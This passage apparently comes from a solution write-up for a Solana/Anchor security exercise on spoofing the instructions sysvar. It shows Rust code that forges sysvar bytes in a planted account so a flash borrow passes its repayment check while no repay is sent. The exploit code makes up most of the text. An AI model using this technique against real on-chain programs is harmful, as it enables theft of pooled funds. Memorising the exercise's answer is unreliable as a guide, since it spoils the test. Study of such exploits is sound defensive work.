            accounts: accounts::FlashBorrowLegacy {
                pool,
                borrower,
                instructions,
            }
            .to_account_metas(None),
            data: instruction::FlashBorrowLegacy { amount }.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::FlashBorrow {
                pool,
                borrower,
                instructions,
            }
            .to_account_metas(None),
            data: instruction::FlashBorrow { amount }.data(),
        },
    }
}

/// A repayment of `amount` lamports (the loan plus its fee).
pub fn repay_ix(borrower: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::FlashRepay {
            pool: pool_address(),
            borrower,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::FlashRepay { amount }.data(),
    }
}

/// The bytes that the runtime writes into the instructions sysvar account for a transaction made of
/// `instructions` (the current index at the end is 0, the first instruction).
#[cfg(not(target_os = "solana"))]
pub fn sysvar_data(instructions: &[Instruction]) -> Vec<u8> {
    use anchor_lang::solana_program::sysvar::instructions::{
        construct_instructions_data, BorrowedAccountMeta, BorrowedInstruction,
    };
    let borrowed: Vec<BorrowedInstruction> = instructions
        .iter()
        .map(|ix| BorrowedInstruction {
            program_id: &ix.program_id,
            accounts: ix
                .accounts
                .iter()
                .map(|meta| BorrowedAccountMeta {
                    pubkey: &meta.pubkey,
                    is_signer: meta.is_signer,
                    is_writable: meta.is_writable,
                })
                .collect(),
            data: &ix.data,
        })
        .collect();
    construct_instructions_data(&borrowed)
}

/// Part 1. The attack that leaves `loan` lamports of the pool with `view.attacker` and sends no
/// `flash_repay`.
#[cfg(not(target_os = "solana"))]
pub fn exploit(target: Target, view: &AttackerView, loan: u64) -> Attack {
    let borrow = borrow_ix(target, view.attacker, view.scratch_account, loan);
    let repay = repay_ix(view.attacker, loan + fee(loan));
    Attack {
        planted: vec![PlantedAccount {
            address: view.scratch_account,
            data: sysvar_data(&[borrow.clone(), repay]),
        }],
        instructions: vec![borrow],
    }
}
```

Full tested solution: [`anchor/solutions/p1318_instructions_sysvar_spoof/src/lib.rs`](../anchor/solutions/p1318_instructions_sysvar_spoof/src/lib.rs)

</details>
